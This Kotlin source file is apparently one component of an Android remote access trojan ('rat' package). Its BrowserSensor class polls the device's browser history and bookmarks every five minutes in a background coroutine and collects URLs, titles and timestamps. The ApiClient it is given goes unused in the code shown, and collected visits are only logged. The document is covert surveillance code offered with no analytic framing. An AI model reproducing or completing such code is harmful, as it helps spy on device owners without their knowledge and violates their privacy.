package com.rudrax.rat.sensors

import android.content.Context
import android.database.Cursor
import android.provider.Browser
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.BrowserVisit
import kotlinx.coroutines.*
import java.text.SimpleDateFormat
import java.util.*

class BrowserSensor(private val context: Context, private val apiClient: ApiClient) {
    
    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false
    
    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncHistory()
                delay(300000) // Sync every 5 minutes
            }
        }
    }
    
    fun stop() {
        isRunning = false
        scope.cancel()
    }
    
    private suspend fun syncHistory() = withContext(Dispatchers.IO) {
        try {
            val cursor: Cursor? = context.contentResolver.query(
                Browser.BOOKMARKS_URI,
                arrayOf(
                    Browser.BookmarkColumns.URL,
                    Browser.BookmarkColumns.TITLE,
                    Browser.BookmarkColumns.DATE
                ),
                null,
                null,
                Browser.BookmarkColumns.DATE + " DESC"
            )
            
            val visits = mutableListOf<BrowserVisit>()
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
            
            cursor?.use {
                while (it.moveToNext()) {
                    val url = it.getString(0) ?: continue
                    val title = it.getString(1) ?: ""
                    val date = it.getLong(2)
                    
                    visits.add(
                        BrowserVisit(
                            url = url,
                            title = title,
                            timestamp = sdf.format(Date(date))
                        )
                    )
                }
            }
            
            if (visits.isNotEmpty()) {
                android.util.Log.d("BrowserSensor", "Synced ${visits.size} browser visits")
            }
            
        } catch (e: Exception) {
            android.util.Log.e("BrowserSensor", "Error syncing browser history", e)
        }
    }
}